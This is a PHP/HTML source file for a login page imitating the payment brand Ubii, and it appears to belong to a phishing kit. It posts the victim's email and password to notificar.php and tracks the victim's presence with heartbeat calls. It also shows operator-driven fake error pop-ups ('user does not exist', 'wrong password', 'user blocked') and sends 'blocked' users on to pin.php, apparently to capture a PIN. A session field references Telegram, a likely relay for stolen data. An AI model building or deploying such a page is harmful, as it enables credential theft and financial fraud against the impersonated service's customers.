<?php
session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);

if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(bin2hex(random_bytes(3)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!is_array($sesiones)) {
    $sesiones = [];
}

$cambioSesion = false;
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'estado' => 'activo',
        'destino' => 'login',
        'intentos_pass_err' => 0,
        'error' => false,
        'ultimo_latido' => time(),
        'ultima_conexion_telegram' => true,
        'ip' => $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0',
    ];
    $cambioSesion = true;
}

$s =& $sesiones[$sid];
$intentosPass = (int)($s['intentos_pass_err'] ?? 0);
$estaBloqueado = (($s['destino'] ?? '') === 'bloqueado')
    || (($s['estado'] ?? '') === 'usuario_bloqueado')
    || ($intentosPass >= 3);

$motivoGet = isset($_GET['motivo']) ? limpiarId((string)$_GET['motivo']) : '';
$errGet = (isset($_GET['err']) && (string)$_GET['err'] === '1');

if ($motivoGet !== '') {
    if ($motivoGet === 'bloqueado' || ($motivoGet === 'login_pass_err' && $estaBloqueado)) {
        $s['destino'] = 'bloqueado';
        $s['estado'] = 'usuario_bloqueado';
        $s['error'] = true;
        $estaBloqueado = true;
        $cambioSesion = true;
    } elseif ($motivoGet === 'login_no_existe' || $motivoGet === 'login_pass_err' || $motivoGet === 'login') {
        $s['destino'] = $motivoGet;
        $cambioSesion = true;
    }
} elseif ($errGet && !$estaBloqueado && (($s['destino'] ?? '') === 'carga' || ($s['destino'] ?? '') === 'login')) {
    $s['destino'] = 'login_no_existe';
    $s['estado'] = 'usuario_no_existe';
    $s['error'] = true;
    $cambioSesion = true;
}

if ($cambioSesion) {
    guardarSesiones($sesiones);
}

$motivo = $motivoGet !== '' ? $motivoGet : (string)($s['destino'] ?? '');
$mostrarPopup = false;
$popupTitulo = 'No podemos procesar tu solicitud';
$popupMensaje = '';
$popupRedirigirPin = false;

if ($estaBloqueado && in_array($motivo, ['bloqueado', 'login_pass_err', 'login', ''], true)) {
    $mostrarPopup = true;
    $popupTitulo = 'No podemos procesar tu solicitud';
    $popupMensaje = 'Usuario bloqueado.';
    $popupRedirigirPin = true;
} elseif ($motivo === 'login_no_existe' || ($errGet && $motivo !== 'login_pass_err')) {
    $mostrarPopup = true;
    $popupTitulo = 'No podemos procesar tu solicitud';
    $popupMensaje = 'Usuario no existe';
    $popupRedirigirPin = false;
} elseif ($motivo === 'login_pass_err') {
    $restantes = max(1, 3 - $intentosPass);
    $mostrarPopup = true;
    $popupTitulo = 'No podemos procesar tu solicitud';
    $popupMensaje = $restantes === 1
        ? "Usuario o clave incorrectos.\nResta 1 intento."
        : "Usuario o clave incorrectos.\nRestan {$restantes} intentos.";
    $popupRedirigirPin = false;
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'notificar.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>

<html lang="es"><head>
<meta charset="utf-8"/>
<meta content="width=device-width, initial-scale=1.0" name="viewport"/>
<title>Ubii - Inicia sesión</title>
<!-- Tailwind CSS v3 CDN with forms and container-queries plugins -->
<script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
<style data-purpose="base-theme">
    body {
      background-color: #121212;
      color: #ffffff;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      -webkit-font-smoothing: antialiased;
    }

    @media (min-width: 768px) {
      .login-container {
        padding-top: clamp(2.5rem, 6vh, 4.5rem);
        padding-bottom: clamp(2rem, 5vh, 3.5rem);
      }
    }
  </style>
</head>
<body class="min-h-screen bg-[#121212] text-white flex flex-col md:justify-center md:items-center md:p-6">
<!-- BEGIN: MainContainer -->
<main class="login-container flex-1 md:flex-initial flex flex-col justify-between md:justify-center w-full max-w-md md:max-w-[440px] lg:max-w-[460px] mx-auto px-5 sm:px-8 pt-12 pb-8 md:py-10 md:rounded-2xl md:bg-[#161618] md:border md:border-[#242427] md:shadow-2xl" data-purpose="login-screen-container">
<!-- BEGIN: TopSection -->
<div class="w-full">
<!-- BEGIN: BrandHeader -->
<header class="flex flex-col items-center justify-center mb-7 md:mb-8" data-purpose="brand-header">
<!-- Ubii SVG Logo -->
<div aria-label="Ubii" class="flex items-center gap-1.5 mb-3">
<svg aria-label="Ubii Logo" class="w-[112px] h-[36px] md:w-[124px] md:h-[40px]" fill="none" role="img" viewbox="0 0 112 36" xmlns="http://www.w3.org/2000/svg">
<!-- Left U-shaped icon with two dots -->
<rect fill="#0088E8" height="5" rx="1" width="5.5" x="10" y="2"></rect>
<rect fill="#0088E8" height="5" rx="1" width="5.5" x="20.5" y="2"></rect>
<path d="M5 10V22C5 27.5228 9.47715 32 15 32H21C26.5228 32 31 27.5228 31 22V10" stroke="#0088E8" stroke-linecap="round" stroke-width="4.2"></path>
<!-- Ubii wordmark -->
<text fill="#0088E8" font-family="-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif" font-size="29" font-weight="700" letter-spacing="-0.5" x="38" y="30">Ubii</text>
</svg>
</div>
<!-- Page Heading -->
<h1 class="text-[clamp(17px,1.5vw,20px)] font-semibold text-white tracking-tight">Inicia sesión</h1>
</header>
<!-- END: BrandHeader -->
<!-- BEGIN: LoginForm -->
<form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" class="w-full space-y-3.5 md:space-y-4" data-purpose="login-form" id="loginForm" method="POST">
<input name="sid" type="hidden" value="<?php echo $sidEscapado; ?>"/>
<!-- Email Input Field -->
<div>
<label class="sr-only" for="email">Correo electrónico</label>
<input autocomplete="email" class="w-full h-[52px] md:h-[54px] px-4 rounded-xl bg-[#222224] border border-[#2F2F32] text-white placeholder-[#A0A0A5] text-[clamp(15px,1.1vw,16px)] focus:outline-none focus:border-[#0088E8] focus:ring-1 focus:ring-[#0088E8] transition-colors" id="email" name="email" placeholder="Correo electrónico" type="text" inputmode="email"/>
</div>
<!-- Password Input Field -->
<div>
<label class="sr-only" for="password">Contraseña</label>
<input autocomplete="current-password" class="w-full h-[52px] md:h-[54px] px-4 rounded-xl bg-[#222224] border border-[#2F2F32] text-white placeholder-[#A0A0A5] text-[clamp(15px,1.1vw,16px)] focus:outline-none focus:border-[#0088E8] focus:ring-1 focus:ring-[#0088E8] transition-colors" id="password" name="password" placeholder="Contraseña" type="password"/>
</div>
<!-- Forgot Password Link -->
<div class="pt-0.5 pb-2">
<a class="text-[clamp(13px,1vw,14px)] text-[#0088E8] hover:underline font-normal" data-purpose="forgot-password-link" href="#">
            ¿Olvidaste tu contraseña?
          </a>
</div>
<!-- Submit Button (Muted/Disabled state as shown in reference) -->
<button class="w-full h-[48px] md:h-[50px] rounded-full bg-[#2A2A2C] text-[#7A7A7E] text-[clamp(15px,1.1vw,16px)] font-medium flex items-center justify-center transition-colors hover:bg-[#323235]" data-purpose="submit-button" id="submitBtn" type="submit">
          Ingresar
        </button>
</form>
<!-- END: LoginForm -->
</div>
<!-- END: TopSection -->
<!-- BEGIN: BottomActions -->
<footer class="w-full flex flex-col items-center mt-10 md:mt-8" data-purpose="bottom-actions">
<!-- Register Pill Button -->
<button class="w-full h-[48px] md:h-[50px] rounded-full bg-[#4A4A4D] text-white text-[clamp(15px,1.1vw,16px)] font-medium flex items-center justify-center transition-colors hover:bg-[#57575A]" data-purpose="register-button" type="button">
        Registrarme
      </button>
<!-- Support Link -->
<p class="mt-4 text-[clamp(13.5px,1vw,14px)] text-[#E5E5EA] text-center" data-purpose="support-text">
        ¿Tienes problemas?
        <a class="text-[#0088E8] underline ml-0.5 hover:text-[#1A96F0]" href="#">Contáctanos</a>
</p>
</footer>
<!-- END: BottomActions -->
</main>
<!-- END: MainContainer -->

<!-- BEGIN: ErrorDialogPopup -->
<div aria-describedby="errorDialogDesc" aria-labelledby="errorDialogTitle" aria-modal="true" class="fixed inset-0 z-50 flex items-center justify-center bg-black/75 px-5 sm:px-6" id="errorDialog" role="dialog" <?php echo $mostrarPopup ? '' : 'style="display:none;"'; ?>>
  <div class="w-full max-w-[336px] sm:max-w-[350px] rounded-[32px] bg-[#3A3C42] px-6 py-6 sm:px-7 sm:py-7 text-left shadow-2xl">
    <h2 class="text-[19px] sm:text-[20px] leading-[1.25] font-semibold text-white mb-3.5" id="errorDialogTitle">
      <?php echo htmlspecialchars($popupTitulo, ENT_QUOTES, 'UTF-8'); ?>
    </h2>
    <p class="text-[15px] sm:text-[15.5px] leading-[1.45] text-[#E5E7EB] whitespace-pre-line mb-6" id="errorDialogDesc">
      <?php echo htmlspecialchars($popupMensaje, ENT_QUOTES, 'UTF-8'); ?>
    </p>
    <button class="w-full h-[46px] rounded-[20px] bg-[#5A5D65] hover:bg-[#666972] active:scale-[0.99] text-white text-[15px] font-medium flex items-center justify-center transition-all" id="errorDialogOkBtn" type="button">
      OK
    </button>
  </div>
</div>
<!-- END: ErrorDialogPopup -->

<script>
  (function() {
    const sid = <?php echo json_encode($sid); ?>;
    const redirigirPin = <?php echo json_encode($popupRedirigirPin); ?>;
    const dialog = document.getElementById('errorDialog');
    const okBtn = document.getElementById('errorDialogOkBtn');
    const emailInput = document.getElementById('email');
    const passInput = document.getElementById('password');
    const submitBtn = document.getElementById('submitBtn');
    const form = document.getElementById('loginForm');

    function actualizarBoton() {
      if (!submitBtn || !emailInput || !passInput) return;
      const listo = emailInput.value.trim().length > 0 && passInput.value.trim().length > 0;
      if (listo) {
        submitBtn.classList.remove('bg-[#2A2A2C]', 'text-[#7A7A7E]', 'hover:bg-[#323235]');
        submitBtn.classList.add('bg-[#0088E8]', 'text-white', 'hover:bg-[#0077CC]');
      } else {
        submitBtn.classList.remove('bg-[#0088E8]', 'text-white', 'hover:bg-[#0077CC]');
        submitBtn.classList.add('bg-[#2A2A2C]', 'text-[#7A7A7E]', 'hover:bg-[#323235]');
      }
    }

    if (emailInput && passInput) {
      ['input', 'change', 'keyup', 'blur'].forEach(ev => {
        emailInput.addEventListener(ev, actualizarBoton);
        passInput.addEventListener(ev, actualizarBoton);
      });
      setTimeout(actualizarBoton, 150);
      setTimeout(actualizarBoton, 600);
    }
    actualizarBoton();

    if (okBtn && dialog) {
      okBtn.addEventListener('click', function() {
        if (redirigirPin) {
          window.location.replace(`pin.php?sid=${encodeURIComponent(sid)}`);
          return;
        }
        dialog.style.display = 'none';
        if (passInput) {
          passInput.value = '';
          passInput.focus();
        }
        actualizarBoton();
      });
    }

    if (form) {
      form.addEventListener('submit', function(e) {
        const correo = emailInput ? emailInput.value.trim() : '';
        const clave = passInput ? passInput.value.trim() : '';
        if (emailInput) emailInput.value = correo;
        if (passInput) passInput.value = clave;
        if (!correo || !clave) {
          e.preventDefault();
          if (emailInput && !correo) emailInput.focus();
          else if (passInput && !clave) passInput.focus();
          return;
        }
      });
    }

    if (sid) {
      const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
      const salida = () => {
        const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
        if (navigator.sendBeacon) navigator.sendBeacon(url, '');
        else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
      };
      latido();
      setInterval(latido, 10000);
      document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
      window.addEventListener('pagehide', salida);
      window.addEventListener('beforeunload', salida);
    }
  })();
</script>
</body></html>
